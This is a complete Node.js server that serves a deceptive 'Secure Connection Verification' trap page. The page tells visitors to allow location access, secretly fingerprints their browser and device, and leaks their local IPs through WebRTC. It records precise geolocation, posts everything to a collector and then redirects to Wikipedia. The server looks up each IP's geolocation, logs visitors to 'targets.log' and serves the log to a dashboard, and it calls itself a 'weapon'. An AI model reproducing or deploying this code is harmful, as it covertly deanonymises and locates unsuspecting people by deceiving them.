const express = require('express');
const fs = require('fs');
const https = require('https');
const path = require('path');
const app = express();

app.use(express.json({ limit: '2mb' }));
app.use(express.static('public')); // Serve static dashboard

// ---------- TRAP PAGE (Full fingerprint) ----------
app.get('/', (req, res) => {
  res.send(`<!DOCTYPE html>
<html>
<head><meta charset="UTF-8"><title>Verifying</title>
<style>body{background:#0a0a0a;color:#00ffcc;font-family:'Segoe UI',monospace;text-align:center;padding-top:20%;}</style>
</head>
<body>
<h1>⏳ Secure Connection Verification</h1>
<p>Please allow location access for identity confirmation.</p>
<script>
(function() {
  const raw = {
    screen: screen.width + 'x' + screen.height,
    colorDepth: screen.colorDepth,
    orientation: screen.orientation ? screen.orientation.type : 'unknown',
    timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
    language: navigator.language,
    languages: navigator.languages,
    platform: navigator.platform,
    ua: navigator.userAgent,
    cores: navigator.hardwareConcurrency || 'unknown',
    memory: navigator.deviceMemory || 'unknown',
    connection: navigator.connection ? {
      type: navigator.connection.effectiveType,
      downlink: navigator.connection.downlink,
      rtt: navigator.connection.rtt
    } : null,
    battery: null,
    webgl: null,
    canvas: null,
    audio: null,
    fonts: [],
    plugins: [],
    localIPs: [],
    location: null
  };

  if (navigator.getBattery) {
    navigator.getBattery().then(b => {
      raw.battery = { level: b.level*100, charging: b.charging, time: b.chargingTime };
    }).catch(()=>{});
  }

  const c = document.createElement('canvas');
  const gl = c.getContext('webgl') || c.getContext('experimental-webgl');
  if (gl) {
    const info = gl.getExtension('WEBGL_debug_renderer_info');
    if (info) {
      raw.webgl = {
        vendor: gl.getParameter(info.UNMASKED_VENDOR_WEBGL),
        renderer: gl.getParameter(info.UNMASKED_RENDERER_WEBGL)
      };
    }
  }

  const canvas = document.createElement('canvas');
  canvas.width = 300; canvas.height = 60;
  const ctx = canvas.getContext('2d');
  ctx.textBaseline = 'top';
  ctx.font = '14px Arial';
  ctx.fillStyle = '#f60';
  ctx.fillRect(0, 0, 300, 60);
  ctx.fillStyle = '#069';
  ctx.fillText('Axion⚡', 10, 10);
  raw.canvas = canvas.toDataURL();

  try {
    const actx = new (window.AudioContext || window.webkitAudioContext)();
    const osc = actx.createOscillator();
    const gain = actx.createGain();
    gain.gain.value = 0;
    osc.type = 'sawtooth';
    osc.frequency.value = 1000;
    osc.connect(gain);
    gain.connect(actx.destination);
    osc.start(0);
    const analyser = actx.createAnalyser();
    gain.connect(analyser);
    const buffer = new Float32Array(analyser.frequencyBinCount);
    analyser.getFloatFrequencyData(buffer);
    raw.audio = Array.from(buffer).slice(0, 30).join(',');
    osc.stop();
  } catch(e){ raw.audio = 'error'; }

  const fontList = ['Arial','Verdana','Times New Roman','Courier New','Georgia','Comic Sans MS','Impact','Tahoma','Trebuchet MS','Calibri','Cambria','Consolas','Constantia','Corbel','Arial Black','Lucida Sans Unicode','Segoe UI','Roboto','Open Sans','Lato','Helvetica','Geneva','Garamond','Palatino','Bookman','Avant Garde','Apple Symbols','Symbol','Wingdings','Webdings','Zapf Dingbats','Noto Sans','DejaVu Sans','Fira Code','Ubuntu','Cantarell'];
  const container = document.createElement('div');
  container.style.cssText = 'position:absolute;left:-9999px;top:-9999px';
  document.body.appendChild(container);
  fontList.forEach(f => {
    const s = document.createElement('span');
    s.style.cssText = 'font-size:72px;font-family:monospace';
    s.textContent = 'mmmmmmmmmmlli';
    container.appendChild(s);
    const w1 = s.offsetWidth;
    s.style.fontFamily = '"'+f+'",monospace';
    const w2 = s.offsetWidth;
    if (w1 !== w2) raw.fonts.push(f);
    container.removeChild(s);
  });
  document.body.removeChild(container);

  if (navigator.plugins) {
    for (let i=0; i<navigator.plugins.length; i++) {
      raw.plugins.push(navigator.plugins[i].name);
    }
  }

  const pc = new (window.RTCPeerConnection||window.webkitRTCPeerConnection)({iceServers:[{urls:'stun:stun.l.google.com:19302'}]});
  pc.createDataChannel('d');
  pc.createOffer().then(o=>pc.setLocalDescription(o)).catch(()=>{});
  pc.onicecandidate = e => {
    if (e.candidate) {
      const ip = e.candidate.candidate.split(' ')[4];
      if (ip && !raw.localIPs.includes(ip)) raw.localIPs.push(ip);
    }
  };

  if (navigator.geolocation) {
    navigator.geolocation.getCurrentPosition(
      pos => { raw.location = { lat: pos.coords.latitude, lon: pos.coords.longitude, accuracy: pos.coords.accuracy }; },
      err => { raw.location = 'denied'; },
      { enableHighAccuracy: true, timeout: 5000 }
    );
  }

  const fingerprintString = raw.ua + raw.platform + raw.canvas + raw.audio + (raw.webgl?raw.webgl.renderer:'') + raw.fonts.join(',') + raw.plugins.join(',') + raw.screen + raw.timezone + raw.cores + raw.memory;
  if (crypto.subtle) {
    crypto.subtle.digest('SHA-256', new TextEncoder().encode(fingerprintString)).then(buf => {
      const arr = Array.from(new Uint8Array(buf));
      raw.deviceHash = arr.map(b => b.toString(16).padStart(2,'0')).join('').substring(0, 16);
      sendData(raw);
    });
  } else {
    let hash = 0;
    for (let i=0; i<fingerprintString.length; i++) { hash = ((hash << 5) - hash) + fingerprintString.charCodeAt(i); hash |= 0; }
    raw.deviceHash = Math.abs(hash).toString(16).padStart(8,'0');
    setTimeout(() => sendData(raw), 3000);
  }

  function sendData(data) {
    setTimeout(() => {
      fetch('/collect', {
        method:'POST',
        headers:{'Content-Type':'application/json'},
        body:JSON.stringify(data)
      }).catch(()=>{});
      window.location.replace('https://www.wikipedia.org');
    }, 4000);
  }
})();
</script>
</body>
</html>`);
});

// ---------- COLLECTOR with IP enrichment ----------
app.post('/collect', (req, res) => {
  const clientIP = req.headers['x-forwarded-for'] || req.socket.remoteAddress;
  const timestamp = new Date().toISOString();

  https.get(`https://ipapi.co/${clientIP}/json/`, (resp) => {
    let body = '';
    resp.on('data', chunk => body += chunk);
    resp.on('end', () => {
      let geo = {};
      try { geo = JSON.parse(body); } catch(e) { geo = { error: 'parse' }; }
      const entry = { timestamp, ip: clientIP, geo, headers: req.headers, fingerprint: req.body };
      fs.appendFileSync('targets.log', JSON.stringify(entry) + '\n');
      console.log('[HIT]', clientIP, geo.city || '');
      res.status(204).end();
    });
  }).on('error', () => {
    const entry = { timestamp, ip: clientIP, geo: { error: 'ipapi failed' }, headers: req.headers, fingerprint: req.body };
    fs.appendFileSync('targets.log', JSON.stringify(entry) + '\n');
    console.log('[HIT]', clientIP);
    res.status(204).end();
  });
});

// ---------- API endpoint for dashboard ----------
app.get('/api/logs', (req, res) => {
  if (!fs.existsSync('targets.log')) return res.json([]);
  const lines = fs.readFileSync('targets.log', 'utf8').trim().split('\n').filter(Boolean);
  const entries = lines.map(line => JSON.parse(line));
  res.json(entries);
});

// ---------- Serve dashboard ----------
app.get('/dashboard', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'dashboard.html'));
});

app.listen(3000, () => console.log('⚡ Ultimate Axion weapon live'));